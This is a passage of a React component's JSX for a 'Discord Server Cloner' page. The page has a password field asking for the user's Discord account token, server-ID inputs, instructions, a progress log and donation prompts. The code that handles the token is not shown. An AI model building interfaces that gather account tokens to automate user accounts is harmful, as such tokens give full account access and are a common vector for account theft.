                    alt={userInfo.username}
                    className="w-10 h-10 rounded-full ring-2 ring-[#5865F2] ring-offset-2 ring-offset-[#1a1a1a]"
                  />
                ) : (
                  <Shield className="w-8 h-8 text-[#5865F2] transition-all duration-300 group-hover:text-white" />
                )}
              </div>
              <div>
                <h1 className="text-3xl font-bold bg-gradient-to-r from-[#5865F2] to-[#7289DA] bg-clip-text text-transparent">
                  Discord Server Cloner
                </h1>
                <p
                  className={`text-sm flex items-center gap-2 font-medium ${userInfo ? "bg-green-500/10 text-green-400 px-3 py-1 rounded-full" : "text-gray-400"}`}
                >
                  <span className={`w-2 h-2 rounded-full ${userInfo ? "bg-green-500 animate-pulse" : "bg-gray-500"}`} />
                  {userInfo ? (
                    <>
                      Logged in as{" "}
                      <span className="font-bold bg-gradient-to-r from-green-400 to-emerald-400 bg-clip-text text-transparent">
                        {userInfo.username}
                        {userInfo.discriminator}
                      </span>
                    </>
                  ) : (
                    "Premium Edition • Developed by Anas"
                  )}
                </p>
              </div>
            </div>
            <div className="flex items-center gap-3 w-full sm:w-auto">
              <a
                href="https://discord.gg/ffbbrRD8wu"
                target="_blank"
                rel="noopener noreferrer"
                className="flex-1 sm:flex-none flex items-center justify-center gap-2 px-4 py-2 bg-gradient-to-br from-[#1a1a1a] to-[#252525] hover:from-[#252525] hover:to-[#303030] text-gray-100 rounded-lg transition-all duration-300 border border-[#333333] hover:scale-105"
              >
                <svg className="w-5 h-5 text-[#5865F2]" viewBox="0 0 24 24" fill="currentColor">
                  <path d="M20.317 4.37a19.791 19.791 0 0 0-4.885-1.515.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057 19.9 19.9 0 0 0 5.993 3.03.078.078 0 0 0 .084-.028 14.09 14.09 0 0 0 1.226-1.994.076.076 0 0 0-.041-.106 13.107 13.107 0 0 1-1.872-.892.077.077 0 0 1-.008-.128 10.2 10.2 0 0 0 .372-.292.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127 12.299 12.299 0 0 1-1.873.892.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028 19.839 19.839 0 0 0 6.002-3.03.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.956-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.955-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.946 2.418-2.157 2.418z" />
                </svg>
                Join Discord
              </a>
              <button
                onClick={handleDonate}
                className="flex items-center justify-center gap-2 px-4 py-2 bg-gradient-to-br from-[#1a1a1a] to-[#252525] hover:from-[#252525] hover:to-[#303030] text-gray-100 rounded-lg transition-all duration-300 border border-[#333333] hover:scale-105"
              >
                <Coffee className="w-5 h-5 text-[#F6C177]" />
                <span className="hidden sm:inline">Support</span>
              </button>
            </div>
          </div>
        </div>
      </header>

      <main className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-8">
          <div className="space-y-6">
            <div className="bg-gradient-to-br from-[#1a1a1a] to-[#252525] p-6 rounded-xl border border-[#333333] shadow-xl">
              <h2 className="text-xl font-semibold text-gray-100 mb-4 flex items-center gap-2">
                <Settings className="w-5 h-5" />
                Configuration
              </h2>
              <div className="space-y-4">
                <div>
                  <label htmlFor="token" className="block text-sm font-medium text-gray-300 mb-1">
                    Discord Token
                    <span className="text-xs text-gray-500 ml-2">(Required)</span>
                  </label>
                  <input
                    type="password"
                    id="token"
                    value={token}
                    onChange={(e) => setToken(e.target.value)}
                    className="w-full px-4 py-3 bg-[#2a2a2a] border border-[#333333] rounded-lg focus:outline-none focus:ring-2 focus:ring-[#5865F2] focus:border-transparent transition-all duration-200 text-gray-100 placeholder-gray-500 shadow-inner"
                    placeholder="Enter your Discord token"
                  />
                </div>
                <div>
                  <label htmlFor="sourceGuildId" className="block text-sm font-medium text-gray-300 mb-1">
                    Copying Server ID
                    <span className="text-xs text-gray-500 ml-2">(Right click server → Copy ID)</span>
                  </label>
                  <input
                    type="text"
                    id="sourceGuildId"
                    value={sourceGuildId}
                    onChange={(e) => setSourceGuildId(e.target.value)}
                    className="w-full px-4 py-3 bg-[#2a2a2a] border border-[#333333] rounded-lg focus:outline-none focus:ring-2 focus:ring-[#5865F2] focus:border-transparent transition-all duration-200 text-gray-100 placeholder-gray-500 shadow-inner group"
                    placeholder="Enter copying server ID"
                  />
                  <p className="mt-1 text-xs text-gray-400">
                    Enable Developer Mode in Discord Settings → App Settings → Advanced to see Copy ID option
                  </p>
                </div>
                <div>
                  <label htmlFor="targetGuildId" className="block text-sm font-medium text-gray-300 mb-1">
                    Pasting Server ID
                    <span className="text-xs text-gray-500 ml-2">(Right click server → Copy ID)</span>
                  </label>
                  <input
                    type="text"
                    id="targetGuildId"
                    value={targetGuildId}
                    onChange={(e) => setTargetGuildId(e.target.value)}
                    className="w-full px-4 py-3 bg-[#2a2a2a] border border-[#333333] rounded-lg focus:outline-none focus:ring-2 focus:ring-[#5865F2] focus:border-transparent transition-all duration-200 text-gray-100 placeholder-gray-500 shadow-inner group"
                    placeholder="Enter pasting server ID"
                  />
                  <p className="mt-1 text-xs text-gray-400">
                    This is the ID of the new server where you want to paste everything
                  </p>
                </div>
                <button
                  onClick={cloneServer}
                  disabled={isLoading}
                  className="w-full flex items-center justify-center gap-2 px-6 py-3 bg-[#5865F2] hover:bg-[#4752C4] disabled:bg-[#36393f] text-white rounded-lg font-medium transition-all duration-200 disabled:cursor-not-allowed hover:scale-[1.02] active:scale-[0.98]"
                >
                  {isLoading ? (
                    <>
                      <Rocket className={`w-5 h-5 ${isRocketAnimating ? "animate-rocket" : ""}`} />
                      Cloning Server...
                    </>
                  ) : (
                    <>
                      <Rocket className="w-5 h-5" />
                      Clone Server
                    </>
                  )}
                </button>
                {error && (
                  <div className="flex items-center gap-2 text-red-400 bg-red-400/10 px-4 py-2 rounded-lg">
                    <AlertCircle className="w-5 h-5" />
                    <span className="font-medium">{error}</span>
                  </div>
                )}
              </div>
            </div>

            <div className="bg-gradient-to-br from-[#1a1a1a] to-[#252525] p-6 rounded-xl border border-[#333333] shadow-xl">
              <h2 className="text-xl font-semibold text-gray-100 mb-4 flex items-center gap-2">
                <Info className="w-5 h-5" />
                Instructions
              </h2>
              <div className="space-y-4 text-gray-300">
                <p className="flex items-start gap-2">
                  <span className="font-bold text-[#5865F2] mt-1">1.</span>
                  Create a new Discord server where you want to clone to
                </p>
                <p className="flex items-start gap-2">
                  <span className="font-bold text-[#5865F2] mt-1">2.</span>
                  Enter your Discord token (required for authentication)
                </p>
                <p className="flex items-start gap-2">
                  <span className="font-bold text-[#5865F2] mt-1">3.</span>
                  Enter the source server ID (server to clone from)
                </p>
                <p className="flex items-start gap-2">
                  <span className="font-bold text-[#5865F2] mt-1">4.</span>
                  Enter the target server ID (new server to clone to)
                </p>
                <p className="flex items-start gap-2">
                  <span className="font-bold text-[#5865F2] mt-1">5.</span>
                  Click "Clone Server" and wait for the process to complete
                </p>
              </div>
            </div>
          </div>

          <div className="space-y-6">
            <div className="bg-gradient-to-br from-[#1a1a1a] to-[#252525] p-6 rounded-xl border border-[#333333] shadow-xl">
              <h2 className="text-xl font-semibold text-gray-100 mb-4">Progress Log</h2>
              <div
                id="progress-container"
                className="h-[500px] overflow-y-auto custom-scrollbar bg-[#000000] rounded-lg p-6 font-mono text-sm shadow-inner"
              >
                {cloneProgress.length === 0 ? (
                  <div className="text-gray-500 text-center mt-4 flex flex-col items-center gap-4">
                    <Server className="w-8 h-8 opacity-50" />
                    Waiting to start cloning...
                  </div>
                ) : (
                  cloneProgress.map((message, index) => (
                    <div key={index} className="text-green-400 mb-2 animate-terminal-text">
                      {message}
                    </div>
                  ))
                )}
              </div>
            </div>
          </div>
        </div>
      </main>

      {/* Success Notification */}
      {showSuccessNotification && (
        <div className="fixed bottom-4 right-4 bg-green-500 text-white px-6 py-3 rounded-lg shadow-lg flex items-center gap-2 animate-slide-in">
          <Check className="w-5 h-5" />
          Server cloned successfully!
        </div>
      )}

      {/* Donate Notification */}
      {showDonateNotification && (
        <div className="fixed bottom-4 right-4 bg-[#F6C177] text-black px-6 py-3 rounded-lg shadow-lg flex items-center gap-2 animate-slide-in">
          <Heart className="w-5 h-5" />
          UPI ID copied to clipboard!
        </div>
      )}

      {/* Protected Server Error */}
      {showProtectedError && (
        <div className="fixed inset-0 flex items-center justify-center z-50 bg-black/50 backdrop-blur-sm animate-fade-in">
          <div className="bg-red-500 text-white px-8 py-6 rounded-xl shadow-2xl animate-bounce-in text-xl font-bold flex items-center gap-3">
            <AlertCircle className="w-6 h-6" />
            You Cant Clone Attapadi Brothers Cry About it
          </div>
        </div>
      )}
    </div>
  )
}

export default App

